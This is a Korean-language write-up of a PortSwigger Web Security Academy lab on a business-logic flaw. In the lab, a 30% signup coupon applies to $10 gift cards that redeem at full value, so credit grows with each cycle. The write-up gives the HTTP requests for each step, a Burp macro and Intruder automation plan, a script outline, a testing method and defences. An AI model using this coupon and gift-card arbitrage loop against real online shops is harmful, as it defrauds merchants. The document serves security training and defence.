# Lab: Infinite money logic flaw

## 개요

- **난이도**: Practitioner
- **주제**: Business Logic — 상품권/쿠폰 순환 / 가치 교환 루프 / 무한 이득
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-infinite-money

## 목표

구매 워크플로우의 로직 결함을 이용해 **store credit 을 무한히 늘린 뒤**,
"Lightweight l33t leather jacket" 을 구매한다.

- 계정: `wiener:peter`
- 보유 store credit: `$100.00`
- 재킷 정가: `$1337.00`

## 배경 개념 — 무한 이득 루프(Infinite Money)

```
[이 랩의 구조]
  뉴스레터 가입 시 30% 할인 쿠폰(SIGNUP30)을 받는다.
  상품권(Gift Card)은 $10 짜리이며, 구매 후 코드를 입력해
  store credit 으로 교환할 수 있다.

[가치 교환 루프]
  상품권 구매 가격 : $10
  쿠폰 30% 할인    : -$3
  실제 결제 금액    : $7
  상품권 교환 가치  : $10
  ---------------------------------
  순이익            : +$3 (매 사이클)

[핵심]
  할인 쿠폰이 "상품권"에도 적용되고,
  상품권은 할인 여부와 무관하게 액면가($10)로 교환된다.
  → 구매-교환을 반복할수록 크레딧이 계속 증가한다.
```

```
[무한 루프]
  $7 결제 → $10 상품권 → $10 교환 → +$3
  → 늘어난 크레딧으로 다시 상품권 구매 → 반복
```

## 취약 지점

```
[근본 원인]
  1) 할인 쿠폰이 상품권(Gift Card) 구매에도 적용된다.
  2) 상품권 교환 가치가 실제 결제 금액과 무관하게 액면가로 고정되어 있다.
  3) 쿠폰 재사용/상품권 구매-교환 횟수에 대한 제한이 없다.
  4) 구매와 교환 사이의 가치 일관성 검증이 없다.
  5) 동일 계정에서 반복 구매-교환을 탐지/차단하지 않는다.
```

## 공격 단계

### 1단계 — 쿠폰 확보

로그인 후 페이지 하단의 뉴스레터에 가입해 `SIGNUP30` 쿠폰을 얻는다.

```http
POST /sign-up HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&email=<email>
```

```
[쿠폰]
  SIGNUP30 : 30% 할인
```

### 2단계 — 상품권 구매에 쿠폰 적용

`$10` 상품권을 장바구니에 담고 쿠폰을 적용한다.

```http
POST /cart HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

productId=2&redir=CART&quantity=1
```

```http
POST /cart/coupon HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&coupon=SIGNUP30
```

```
[가격 변화]
  상품권 $10.00 → 쿠폰 30% → $7.00
```

### 3단계 — 결제 후 상품권 코드 확인

결제를 완료하고 주문 확인 페이지에서 상품권 코드를 확인한다.

```http
POST /cart/checkout HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>
```

```
[응답]
  303 → /cart/order-confirmation?order-confirmed=true
```

```http
GET /cart/order-confirmation?order-confirmed=true HTTP/1.1
Host: <lab-host>
```

```
[확인]
  "You have bought the following gift cards:"
  Code: <GIFT-CARD-CODE>
```

### 4단계 — 상품권 교환

My account 페이지의 상품권 폼에서 코드를 입력해 store credit 으로 교환한다.

```http
POST /gift-card HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&gift-card=<GIFT-CARD-CODE>
```

```
[결과]
  store credit +$10
  실제 결제는 $7 이었으므로 순이익 +$3
```

### 5단계 — 반복 및 재킷 구매

같은 사이클을 반복해 크레딧을 늘린다.
효율을 높이려면 상품권을 **여러 개 한 번에** 구매하고 쿠폰을 적용한 뒤
코드를 일괄 교환하면 된다.

```
예) 상품권 99개 주문
  결제: 99 × $7 = $693
  교환: 99 × $10 = $990
  순이익: +$297 (한 주문)
```

크레딧이 재킷 가격(`$1337`) 이상이 되면 재킷을 구매한다.

```http
POST /cart HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

productId=1&redir=CART&quantity=1
```

```http
POST /cart/checkout HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>
```

```
[정리]
  뉴스레터 가입 → SIGNUP30 확보
    → 상품권($10) 구매 + 30% 쿠폰 적용 ($7 결제)
    → 상품권 코드 확인
    → $10 로 교환 (+$3 이익)
    → 반복해 크레딧 증가
    → 재킷($1337) 구매 → 랩 해결
```

## 자동화 관점

```
[Burp]
  - Macro Recorder 로 다음 요청 시퀀스를 등록:
      POST /cart
      POST /cart/coupon
      POST /cart/checkout
      GET  /cart/order-confirmation?order-confirmed=true
      POST /gift-card
  - 주문 확인 응답에서 gift-card 코드를 추출해
    POST /gift-card 의 파라미터로 전달.
  - Null payloads Intruder + Resource Pool(Max concurrent=1) 로 반복.

[스크립트]
  - 로그인 후 크레딧을 조회.
  - 크레딧으로 살 수 있는 만큼 상품권을 배치로 구매(최대 99개/요청).
  - 쿠폰 적용 → 결제 → 확인 페이지에서 코드 추출 → 일괄 교환.
  - 크레딧 ≥ 재킷 가격이 되면 재킷 구매 후 order-confirmation 까지 확인.
  - 확인 페이지에 이전 주문 코드가 함께 보일 수 있으므로
    이미 사용한 코드는 교환 실패(400)로 무시하거나, 신규 코드만 선별한다.
```

## 비즈니스 로직 테스트 방법론

```
[1] 가치가 변환되는 지점 찾기
  - 화폐/포인트/상품권/쿠폰/리워드 간 교환 관계.
  - "구매 가격"과 "교환 가치"가 다른 경로를 확인.

[2] 할인·쿠폰 적용 범위 확인
  - 쿠폰이 상품권/현금성 자산에도 적용되는가.
  - 할인된 가격으로 산 자산이 정가로 교환되는가.

[3] 반복·재사용 가능성
  - 같은 쿠폰을 여러 주문에 재사용할 수 있는가.
  - 구매-교환 사이클에 횟수/금액 제한이 있는가.
  - 배치 구매(수량 99)로 이득을 확대할 수 있는가.

[4] 자동화 가능성
  - 전체 사이클이 CSRF/세션만으로 반복 가능한지.
  - 코드 추출·재입력이 자동화 가능한지.

[5] 이상 거래 탐지
  - 동일 계정의 대량 상품권 구매/교환, 비정상 이득 패턴을 모니터링하는지.
```

## 방어

```
[근본 원칙]
  할인 쿠폰과 현금성 자산(상품권)을 분리하고,
  구매 가격과 교환 가치의 일관성을 서버가 보장한다.

[구체적 방어]
  1. 상품권에 쿠폰 적용 금지
     - Gift Card, 예치금, 포인트 등 현금성 상품은 할인 대상에서 제외.
     - 쿠폰 적용 가능 상품 화이트리스트/블랙리스트 관리.

  2. 교환 가치와 결제 금액 연동
     - 상품권 교환 가치가 실제 결제 금액을 넘지 않도록 검증.
     - 할인 구매분은 할인된 가치로만 교환되도록 처리.

  3. 사용 제한
     - 쿠폰 1회 사용, 계정당/주문당 상품권 구매·교환 한도.
     - 반복 구매-교환 사이클에 대한 rate limit 및 락.

  4. 거래 모니터링
     - 동일 계정의 대량 상품권 구매/교환, 비정상 이득 패턴 탐지.
     - 의심 거래 자동 차단 및 알림.

  5. 원자성/검증
     - 구매·쿠폰 적용·교환을 하나의 트랜잭션으로 검증.
     - 총 결제액/잔액/교환 가치를 서버에서 재계산.
```

## 핵심 정리

- `SIGNUP30` 쿠폰이 **$10 상품권 구매에도 적용**되어 $7에 구매할 수 있었고,
  상품권은 할인 여부와 무관하게 **$10 로 교환**되어 매 사이클 +$3 이익이 발생했다.
- 이 사이클을 반복(배치 구매 포함)해 크레딧을 재킷 가격 이상으로 늘린 뒤 재킷을 구매했다.
- 본질은 **할인 쿠폰과 현금성 자산의 경계가 무너진 가치 교환 루프**다.
- 방어는 **상품권 쿠폰 적용 금지 + 교환 가치와 결제 금액 연동 + 사용/거래 한도 + 모니터링**이다.

## 배운 점

- 쿠폰·포인트·상품권처럼 가치가 변환되는 기능은 "무한 이득 루프"가 생기기 쉽다.
- 할인된 가격으로 구매한 자산이 정가로 교환되면 차익 거래가 가능하다.
- 자동화 가능한 반복 사이클은 소액의 이익도 빠르게 큰 금액으로 만들 수 있다.
- 현금성 자산에는 할인·쿠폰·보너스를 적용하지 않고, 구매 가격과 교환 가치를 항상 일치시켜야 한다.
